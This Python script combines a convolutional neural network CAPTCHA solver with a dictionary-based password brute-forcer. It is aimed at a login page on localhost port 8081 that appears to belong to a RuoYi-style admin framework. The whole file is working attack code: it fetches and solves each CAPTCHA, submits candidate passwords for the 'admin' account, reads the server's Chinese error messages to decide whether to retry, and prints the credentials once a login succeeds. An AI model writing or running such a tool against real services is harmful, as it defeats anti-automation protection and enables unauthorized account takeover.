import os
import torch
import torch.nn as nn
from torchvision import transforms
from PIL import Image
import requests
import io
import time

# ================= 1. 基础配置 =================
CONFIG = {
    "model_path": "captcha_model_v2.pth",
    "char_set": "0123456789abcdefghijklmnopqrstuvwxyz",
    "captcha_len": 4,
    "img_height": 60,
    "img_width": 160,
    "captcha_url": "http://127.0.0.1:8081/captcha/captchaImage?type=char",
    "submit_url": "http://127.0.0.1:8081/login",
    # 爆破配置
    "dict_path": "passwords.txt",  # 你的密码字典路径
    "username": "admin",
    "retry_on_captcha_error": True  # 验证码识别错误是否重试
}

DEVICE = torch.device("mps" if torch.backends.mps.is_available() else ("cuda" if torch.cuda.is_available() else "cpu"))
CHAR_SET_LEN = len(CONFIG["char_set"])
idx_to_char = {i: char for i, char in enumerate(CONFIG["char_set"])}


# ================= 2. 模型结构 =================
class CaptchaCNN(nn.Module):
    def __init__(self):
        super(CaptchaCNN, self).__init__()
        self.layer = nn.Sequential(
            nn.Conv2d(1, 32, 3, padding=1), nn.BatchNorm2d(32), nn.ReLU(), nn.MaxPool2d(2),
            nn.Conv2d(32, 64, 3, padding=1), nn.BatchNorm2d(64), nn.ReLU(), nn.MaxPool2d(2),
            nn.Conv2d(64, 128, 3, padding=1), nn.BatchNorm2d(128), nn.ReLU(), nn.MaxPool2d(2),
            nn.Conv2d(128, 256, 3, padding=1), nn.BatchNorm2d(256), nn.ReLU(), nn.MaxPool2d(2)
        )
        self.fc = nn.Sequential(
            nn.Linear(256 * 10 * 3, 1024), nn.Dropout(0.5), nn.ReLU(),
            nn.Linear(1024, CONFIG["captcha_len"] * CHAR_SET_LEN)
        )

    def forward(self, x):
        x = self.layer(x)
        x = x.view(x.size(0), -1)
        return self.fc(x)


# ================= 3. 推理逻辑封装 =================
class CaptchaSolver:
    def __init__(self):
        self.model = CaptchaCNN().to(DEVICE)
        self.model.load_state_dict(torch.load(CONFIG["model_path"], map_location=DEVICE))
        self.model.eval()
        self.transform = transforms.Compose([
            transforms.Resize((CONFIG["img_height"], CONFIG["img_width"])),
            transforms.ToTensor(),
            transforms.Normalize((0.5,), (0.5,))
        ])

    def solve(self, image_bytes):
        image = Image.open(io.BytesIO(image_bytes)).convert('L')
        img_tensor = self.transform(image).unsqueeze(0).to(DEVICE)
        with torch.no_grad():
            output = self.model(img_tensor).view(CONFIG["captcha_len"], CHAR_SET_LEN)
            preds = torch.argmax(output, dim=1)
            return "".join([idx_to_char[p.item()] for p in preds])


# ================= 4. 暴力破解主逻辑 =================
def brute_force():
    solver = CaptchaSolver()

    # 读取字典
    if not os.path.exists(CONFIG["dict_path"]):
        print(f"找不到字典文件: {CONFIG['dict_path']}")
        return

    with open(CONFIG["dict_path"], "r", encoding="utf-8") as f:
        passwords = [line.strip() for line in f if line.strip()]

    print(f"加载字典成功，准备开始爆破，共 {len(passwords)} 个密码...")

    for pwd in passwords:
        success = False
        while not success:  # 针对当前密码的循环（直到验证码正确或登录成功）
            session = requests.Session()
            headers = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"}

            try:
                # 1. 获取验证码
                resp_captcha = session.get(CONFIG["captcha_url"], timeout=5)
                code = solver.solve(resp_captcha.content)

                # 2. 提交登录
                payload = {
                    "username": CONFIG["username"],
                    "password": pwd,
                    "validateCode": code,
                    "rememberMe": "false"
                }

                print(f"尝试密码: {pwd} | 识别验证码: {code} ... ", end="")
                resp_submit = session.post(CONFIG["submit_url"], data=payload, headers=headers)
                result_text = resp_submit.text

                # 3. 结果判定 (根据若依等框架常见返回内容修改关键字)
                if "验证码错误" in result_text or "验证码已失效" in result_text:
                    print("验证码识别错误，正在重试当前密码...")
                    continue  # 不跳出循环，继续尝试当前 pwd

                elif "密码错误" in result_text or "帐号或密码错误" in result_text:
                    print("验证码正确，但密码错误。")
                    success = True  # 跳出当前 pwd 的循环，尝试下一个

                elif "登录成功" in result_text or resp_submit.status_code == 302:
                    print("\n" + "*" * 30)
                    print(f"爆破成功！")
                    print(f"用户名: {CONFIG['username']}")
                    print(f"密  码: {pwd}")
                    print("*" * 30)
                    return  # 结束程序

                else:
                    print(f"未知返回内容: {result_text[:50]}...")
                    success = True  # 避免死循环，跳过该密码

            except Exception as e:
                print(f"请求异常: {e}")
                time.sleep(1)
                continue  # 异常重试


if __name__ == "__main__":
    brute_force()